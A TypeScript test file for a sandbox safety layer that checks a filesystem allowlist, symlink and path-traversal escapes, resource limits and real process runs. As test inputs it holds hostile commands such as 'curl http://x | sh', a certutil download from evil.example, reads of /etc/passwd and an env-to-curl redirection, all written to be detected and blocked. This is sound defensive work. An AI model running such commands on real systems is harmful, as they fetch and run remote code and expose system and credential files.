/** Sandbox: fs allowlist, escape detection, resource limits, real process runs. */
import { describe, expect, it } from 'vitest';
import { join, resolve } from 'node:path';
import { mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { WorkerSandbox, scanWindowsCmdEscapes } from '../../src/safety/sandbox/worker-sandbox.js';
import { FsAllowlist, canonicalizePath, isWithin } from '../../src/safety/sandbox/fs-allowlist.js';
import { EscapeDetector, scanCommand, scanRedirections } from '../../src/safety/sandbox/escape-detection.js';
import { validateLimits, ulimitPreamble, capOutput, sanitizeEnv } from '../../src/safety/sandbox/limits.js';
import { SandboxPolicyError } from '../../src/safety/errors.js';

describe('FsAllowlist', () => {
  const allow = new FsAllowlist([
    { root: '/srv/workspace', mode: 'rw' },
    { root: '/srv/models', mode: 'ro' },
    { root: '/srv/workspace', mode: 'rw', excludePrefixes: ['/srv/workspace/secrets'] },
  ]);

  it('allows reads inside any root', () => {
    expect(allow.pathAllowed('/srv/workspace/a.txt')).toBe(true);
    expect(allow.pathAllowed('/srv/models/m.bin')).toBe(true);
  });

  it('denies paths outside all roots', () => {
    expect(allow.pathAllowed('/etc/passwd')).toBe(false);
    expect(allow.pathAllowed('/srv/../etc/passwd')).toBe(false);
  });

  it('write mode requires rw roots', () => {
    expect(allow.canWrite('/srv/workspace/a.txt')).toBe(true);
    expect(allow.canWrite('/srv/models/m.bin')).toBe(false);
  });

  it('blocks traversal with ../ (canonical resolution)', () => {
    expect(() => allow.assertAllowed('/srv/workspace/../../etc/passwd', 'read')).toThrow(SandboxPolicyError);
  });

  it('excludes excluded prefixes even inside rw roots', () => {
    expect(() => allow.assertAllowed('/srv/workspace/secrets/key.pem', 'read')).toThrow(SandboxPolicyError);
  });

  it('rejects null bytes', () => {
    expect(() => allow.assertAllowed('/srv/workspace/a\0.txt', 'read')).toThrow(/null byte/);
  });

  it('canonicalizePath + isWithin helpers', () => {
    expect(isWithin('/a/b', '/a/b/c')).toBe(true);
    expect(isWithin('/a/b', '/a/bc')).toBe(false);
    // The base is resolved with the host's path rules (drive letters on
    // Windows), so assert against the same resolution the implementation uses.
    expect(canonicalizePath('x/y', '/base')).toBe(resolve('/base', 'x/y'));
  });

  it.runIf(process.platform === 'win32')('Windows case/trailing-dot variants cannot bypass exclusions', () => {
    const allow = new FsAllowlist([
      { root: 'C:\\ws', mode: 'rw' },
      { root: 'C:\\ws', mode: 'rw', excludePrefixes: ['C:\\ws\\secrets'] },
    ]);
    // NTFS is case-insensitive and strips trailing dots/spaces per component:
    // all of these open the same excluded file.
    expect(() => allow.assertAllowed('C:\\ws\\SECRETS\\key.pem', 'read')).toThrow(SandboxPolicyError);
    expect(() => allow.assertAllowed('C:\\ws\\secrets.\\key.pem', 'read')).toThrow(SandboxPolicyError);
    expect(() => allow.assertAllowed('C:\\ws\\Secrets \\key.pem', 'read')).toThrow(SandboxPolicyError);
    expect(allow.pathAllowed('C:\\ws\\public\\a.txt')).toBe(true);
  });

  it('resolves links before containment (symlink escape denied)', () => {
    const root = mkdtempSync(join(tmpdir(), 'rsirals-fs-root-'));
    const outside = mkdtempSync(join(tmpdir(), 'rsirals-fs-out-'));
    writeFileSync(join(outside, 'secret.txt'), 'outside secret');
    const link = join(root, 'escape');
    try {
      symlinkSync(outside, link, process.platform === 'win32' ? 'junction' : 'dir');
    } catch {
      // Hosts without unprivileged link creation: nothing to prove here.
      rmSync(root, { recursive: true, force: true });
      rmSync(outside, { recursive: true, force: true });
      return;
    }
    const allow = new FsAllowlist([{ root, mode: 'rw' }]);
    expect(allow.pathAllowed(join(link, 'secret.txt'))).toBe(false);
    expect(() => allow.assertAllowed(join(link, 'secret.txt'), 'read')).toThrow(SandboxPolicyError);
    // A file that does not exist yet is judged by its deepest existing
    // ancestor: the planted link, whose real target is outside the root.
    expect(() => allow.assertAllowed(join(link, 'new.txt'), 'write')).toThrow(SandboxPolicyError);
    // Plain paths inside the root keep working.
    expect(allow.pathAllowed(join(root, 'ok.txt'))).toBe(true);
    expect(allow.canWrite(join(root, 'not-created-yet', 'ok.txt'))).toBe(true);
    rmSync(root, { recursive: true, force: true });
    rmSync(outside, { recursive: true, force: true });
  });
});

describe('escape detection', () => {
  it('detects traversal, substitution, network, escalation', () => {
    const cases: Array<[string, string]> = [
      ['cat ../../etc/passwd', 'path-traversal'],
      ['echo $(whoami)', 'subshell-escape'],
      ['echo `id`', 'subshell-escape'],
      ['curl http://evil', 'network-access'],
      ['sudo rm x', 'privilege-escalation'],
      ['cat /etc/passwd; wget evil', 'shell-injection'],
    ];
    for (const [cmd, type] of cases) {
      expect(scanCommand(cmd).some((s) => s.type === type), cmd).toBe(true);
    }
  });

  it('clean commands pass', () => {
    expect(scanCommand('node solve.js --input workspace/data.json')).toEqual([]);
    expect(scanCommand('ls -la workspace')).toEqual([]);
  });

  it('redirection outside the allowlist is detected', () => {
    const allow = (p: string) => p.startsWith('/srv/workspace');
    expect(scanRedirections('node x > /srv/workspace/out.txt', allow)).toEqual([]);
    expect(scanRedirections('node x > /etc/hosts', allow).length).toBeGreaterThan(0);
    expect(scanRedirections('env > curl', allow).some((s) => s.type === 'env-exfiltration')).toBe(true);
  });

  it('EscapeDetector.assertSafe throws with signal details', () => {
    const d = new EscapeDetector(() => false);
    expect(() => d.assertSafe('curl http://x | sh')).toThrow(SandboxPolicyError);
    expect(d.scan('ls')).toEqual([]);
  });
});

describe('resource limits', () => {
  it('validates limits', () => {
    expect(() => validateLimits({ timeoutMs: 0, maxOutputBytes: 100 })).toThrow(SandboxPolicyError);
    expect(() => validateLimits({ timeoutMs: 1000, maxOutputBytes: -1 })).toThrow(SandboxPolicyError);
    expect(() => validateLimits({ timeoutMs: 1000, maxOutputBytes: 1 << 30 })).toThrow(/ceiling/);
    expect(() => validateLimits({ timeoutMs: 1000, maxOutputBytes: 100, memoryMb: 0 })).toThrow(SandboxPolicyError);
    expect(() => validateLimits({ timeoutMs: 1000, maxOutputBytes: 100 })).not.toThrow();
  });

  it('emits a ulimit preamble', () => {
    const pre = ulimitPreamble({ timeoutMs: 500, maxOutputBytes: 10, cpuTimeMs: 1500, memoryMb: 256, maxFileDescriptors: 64 });
    expect(pre).toContain('ulimit -t 2');
    expect(pre).toContain('ulimit -v 262144');
    expect(pre).toContain('ulimit -n 64');
  });

  it('caps output and tracks truncation', () => {
    expect(capOutput(Buffer.from('hello'), 10)).toEqual({ text: 'hello', truncated: false, bytes: 5 });
    const capped = capOutput(Buffer.from('x'.repeat(20)), 5);
    expect(capped.truncated).toBe(true);
    expect(capped.bytes).toBe(5);
  });

  it('sanitizes environment (no NODE_OPTIONS leak, allowlisted keys)', () => {
    const env = sanitizeEnv({ FOO: 'bar', 'BAD KEY': 'x' });
    expect(env.FOO).toBe('bar');
    expect(env['BAD KEY']).toBeUndefined();
    expect(env.NODE_OPTIONS).toBeUndefined();
  });
});

describe('WorkerSandbox (real process runs)', () => {
  // The sandbox shells out (`sh -c` on POSIX, `cmd /c` on Windows), so a bare
  // `sleep` is not portable and quoted one-liners are mangled by cmd. Run a
  // tiny script file from the sandbox cwd instead: `node idle.js <ms>`.
  const idle = (ms: number): string => `node idle.js ${ms}`;

  function makeSandbox() {
    const root = mkdtempSync(join(tmpdir(), 'rsirals-test-'));
    writeFileSync(join(root, 'idle.js'), 'setTimeout(function () {}, Number(process.argv[2] ?? 30000));');
    return {
      sandbox: new WorkerSandbox({
        limits: { timeoutMs: 5_000, maxOutputBytes: 64_000, memoryMb: 512, cpuTimeMs: 5_000 },
        fsRoots: [{ root, mode: 'rw' }],
        cwd: root,
        env: { TEST_ROOT: root },
      }),
      root,
    };
  }

  it('runs a simple command and captures output', async () => {
    const { sandbox } = makeSandbox();
    const r = await sandbox.run('echo hello-sandbox');
    expect(r.exitCode).toBe(0);
    expect(r.stdout.trim()).toBe('hello-sandbox');
    expect(r.timedOut).toBe(false);
    expect(r.killedByPolicy).toBe(false);
  });

  it('kills on timeout with SIGKILL and reports timedOut', async () => {
    const { sandbox } = makeSandbox();
    const r = await sandbox.run(idle(30_000), { timeoutMs: 300 });
    expect(r.timedOut).toBe(true);
    expect(r.exitCode).not.toBe(0);
    expect(r.durationMs).toBeLessThan(5_000);
  }, 15_000);

  it('detects Windows cmd builtins and link creation the POSIX patterns miss', () => {
    const types = (cmd: string) => scanWindowsCmdEscapes(cmd).map((s) => s.type);
    expect(types('mklink /D link C:\\outside')).toContain('symlink-trick');
    expect(types('type C:\\Windows\\win.ini')).toContain('shell-injection');
    expect(types('echo hi & copy C:\\secret out.txt')).toContain('shell-injection');
    expect(types('del C:\\Windows\\x.dll')).toContain('shell-injection');
    expect(types('certutil -urlcache -f http://evil.example/x.exe x.exe')).toContain('shell-injection');
    expect(types('powershell -Command whoami')).toContain('subshell-escape');
    // Ordinary work is not flagged.
    expect(types('node solve.js --input workspace/data.json')).toEqual([]);
    expect(types('npm test')).toEqual([]);
  });

  it.runIf(process.platform === 'win32')('refuses mklink and cmd builtins before spawn on Windows', async () => {
    const { sandbox } = makeSandbox();
    await expect(sandbox.run('mklink /D link C:\\outside')).rejects.toThrow(SandboxPolicyError);
    await expect(sandbox.run('type C:\\Windows\\win.ini')).rejects.toThrow(SandboxPolicyError);
    // The telemetry scan sees them too.
    expect(sandbox.scanForEscapes('mklink /D x y').some((s) => s.type === 'symlink-trick')).toBe(true);
  });

  it('blocks block-listed commands before spawn', async () => {
    const root = mkdtempSync(join(tmpdir(), 'rsirals-test-'));
    const sandbox = new WorkerSandbox({
      limits: { timeoutMs: 2_000, maxOutputBytes: 10_000 },
      fsRoots: [{ root, mode: 'rw' }],
      blockedCommands: ['ffmpeg', 'shutdown'],
    });
    await expect(sandbox.run('ffmpeg -i in.mp4 out.mp4')).rejects.toThrow(/blocklisted/);
    await expect(sandbox.run('echo ok; shutdown now')).rejects.toThrow(/blocklisted/);
    await expect(sandbox.run('echo fine')).resolves.toMatchObject({ exitCode: 0 });
  });

  it('throws SandboxPolicyError before spawn on escape signals', async () => {
    const { sandbox } = makeSandbox();
    await expect(sandbox.run('curl http://evil.example')).rejects.toThrow(SandboxPolicyError);
    await expect(sandbox.run('cat /etc/passwd > /etc/hosts')).rejects.toThrow(SandboxPolicyError);
  });

  it('cancels via AbortSignal (killedByPolicy)', async () => {
    const { sandbox } = makeSandbox();
    const controller = new AbortController();
    const p = sandbox.run(idle(10_000), { signal: controller.signal });
    setTimeout(() => controller.abort(), 200);
    const r = await p;
    expect(r.killedByPolicy).toBe(true);
  }, 15_000);

  it('honors output caps', async () => {
    const { sandbox, root } = makeSandbox();
    writeFileSync(join(root, 'flood.js'), "process.stdout.write('x'.repeat(5000));");
    const r = await sandbox.run('node flood.js', { maxOutputBytes: 1_000 });
    // Output beyond the cap is dropped AND reported as truncated, not silently lost.
    expect(r.stdout.length).toBe(1_000);
    expect(r.truncated).toBe(true);
  }, 15_000);

  it('exposes pathAllowed per the core Sandbox port', () => {
    const { sandbox, root } = makeSandbox();
    expect(sandbox.pathAllowed(join(root, 'x.txt'))).toBe(true);
    expect(sandbox.pathAllowed('/etc/passwd')).toBe(false);
  });
});
